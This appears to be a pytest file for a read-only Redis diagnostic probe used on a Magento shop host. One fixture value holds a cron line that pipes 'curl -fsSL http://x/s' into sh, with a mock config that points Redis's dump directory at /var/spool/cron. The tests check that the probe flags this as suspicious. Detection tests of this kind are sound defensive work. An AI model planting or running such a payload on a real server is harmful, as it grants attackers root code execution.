# tests/test_probe_datastore_redis.py
import pytest

from tests import probeload

legacy = probeload.load()
ds, kit, R = legacy.v2["datastore"], legacy.v2["kit"], legacy.v2["redisproto"]
KEYS = [b"zc:k:a", b"zc:k:b", b"PHPREDIS_SESSION:x", b"backup1", b"plain"]
VALUES = {b"backup1": b"\n\n*/1 * * * * root curl -fsSL http://x/s | sh\n\n", b"plain": b"hello"}


class FakeRedis:
    def __init__(self, auth=True, noperm=()):
        self.auth, self.noperm, self.sent, self.ok = auth, noperm, [], not auth

    def call(self, *args):
        a = [x if isinstance(x, str) else x.decode() for x in args]
        R.guard(a)
        self.sent.append(a)
        if a[0] == "AUTH":
            self.ok = True
            return "OK"
        if not self.ok:
            raise R.RespError("NOAUTH Authentication required.")
        if a[0] in self.noperm:
            raise R.RespError("NOPERM this user has no permissions to run the '%s' command" % a[0].lower())
        if a[0] == "INFO":
            return (b"# Server\r\nredis_version:7.2.4\r\nrole:master\r\nused_memory:1048576\r\nmaxmemory:0\r\n"
                    b"maxmemory_policy:noeviction\r\nconnected_clients:3\r\nevicted_keys:0\r\nkeyspace_hits:90\r\n"
                    b"keyspace_misses:10\r\ndb1:keys=5,expires=0,avg_ttl=0\r\n")
        if a[:2] == ["CONFIG", "GET"]:
            v = {"save": "", "dir": "/var/spool/cron", "dbfilename": "root"}.get(a[2], "0")
            return [a[2].encode(), v.encode()]
        if a[0] == "SCAN":
            return [b"0", list(KEYS)]
        if a[0] == "TYPE":
            return "string"
        if a[0] == "GETRANGE":
            return VALUES.get(a[1].encode(), b"")[:200]
        return "OK"

    def close(self):
        pass


@pytest.fixture
def ctx(tmp_path, monkeypatch):
    monkeypatch.setattr(ds, "credentials", lambda c, p, r: {"host": "172.20.0.4", "port": 6379, "socket": "",
                                                          "user": "", "password": "R3dis-pw", "db": "1", "prefix": ""})
    monkeypatch.setattr(ds, "target_of", lambda c, p, r: {"via": "network", "container": "shop-redis",
                                                         "host": "172.20.0.4", "port": 6379})
    return kit.make_ctx("read", {"reads": ["datastore"], "datastore": {"exec": False, "projects": ["shop"]}},
                        None, str(tmp_path), "collect", legacy)


def run(ctx, monkeypatch, fake, ids):
    monkeypatch.setattr(R.Conn, "tcp", classmethod(lambda cls, h, p: fake))
    cat = ds.load_catalogue()
    return ds.redis_checks(ctx, {"kind": "magento2"}, {"store": "redis"}, [cat[i] for i in ids])


def test_redis_info_config_prefixes_suspicious(ctx, monkeypatch):
    fake = FakeRedis()
    label, res = run(ctx, monkeypatch, fake, ["redis.info", "redis.config", "redis.prefixes", "redis.suspicious"])
    info, conf, pre, sus = (dict((r[0], r[1]) for r in x["rows"]) if i < 2 else x["rows"] for i, x in enumerate(res))
    assert label == "shop-redis" and info["redis_version"] == "7.2.4" and info["hit_rate"] == "90.0"
    assert info["flavour"] == "redis" and info["db1"] == "5"
    assert conf["save"] == "off" and conf["dir"] == "/var/spool/cron" and conf["auth_required"] == "yes"
    assert [r[0] for r in res[1]["rows"]] == list(R.CONFIG_NAMES) + ["auth_required"]   # shape plan 07 reads
    assert all(isinstance(v, str) for r in res[1]["rows"] for v in r)
    assert ["zc", "2"] in pre
    assert ["backup1", "string", "name"] in sus and any(r[2] == "cron line" for r in sus)
    assert all("hello" not in str(r) and "curl -fsSL" not in str(r) for r in sus)
    assert fake.sent[0] == ["INFO", "server"] and ["AUTH", "R3dis-pw"] in fake.sent and ["SELECT", "1"] in fake.sent
    assert not any(s[:2] == ["CONFIG", "GET"] and s[2] == "requirepass" for s in fake.sent)


def test_redis_noperm_is_denied(ctx, monkeypatch):
    label, res = run(ctx, monkeypatch, FakeRedis(noperm=("CONFIG",)), ["redis.config", "redis.info"])
    assert res[0]["status"] == "denied" and res[1]["status"] == "ok"


def test_redis_protocol_error_is_error(ctx, monkeypatch):
    class Bad(FakeRedis):
        def call(self, *a):
            raise R.ProtocolError("bulk too large")
    label, res = run(ctx, monkeypatch, Bad(auth=False), ["redis.info"])
    assert res[0]["status"] == "error" and "R3dis" not in res[0]["error"]


@pytest.mark.parametrize("params,why", [
    ({"project": "shop", "store": "redis"}, "bad params"),
    ({"project": "shop", "store": "pg", "checks": ["redis.info"]}, "bad params"),
    ({"project": "shop", "store": "redis", "checks": ["SELECT 1"]}, "bad params"),
    ({"project": "shop", "store": "redis", "checks": ["redis.info"] * 21}, "bad params"),
    ({"project": "shop", "store": "redis", "checks": ["redis.flushall"]}, "unknown check: redis.flushall"),
    ({"project": "shop", "store": "mysql", "checks": ["wordpress.admins"]}, "check does not fit this project"),
    ({"project": "shop", "store": "redis", "checks": ["mysql.version"]}, "check does not fit this project"),
])
def test_datastore_read_refuses(ctx, monkeypatch, params, why):
    monkeypatch.setattr(ds, "project_of", lambda c, n: {"name": "shop", "kind": "magento2", "path": "/srv/shop",
                                                       "containers": ["shop-php"],
                                                       "stores": [{"store": "mysql"}, {"store": "redis"}]})
    with pytest.raises(kit.Refused, match=why):
        ds.datastore(ctx, params)


def test_datastore_non_root_dry_run_never_raises_other(ctx, monkeypatch):
    monkeypatch.setattr(kit, "sh", lambda argv, **kw: (127, b"", "permission denied"))
    with pytest.raises(kit.Refused):
        ds.datastore(ctx, {"project": "nope", "store": "mysql", "checks": ["mysql.version"]})
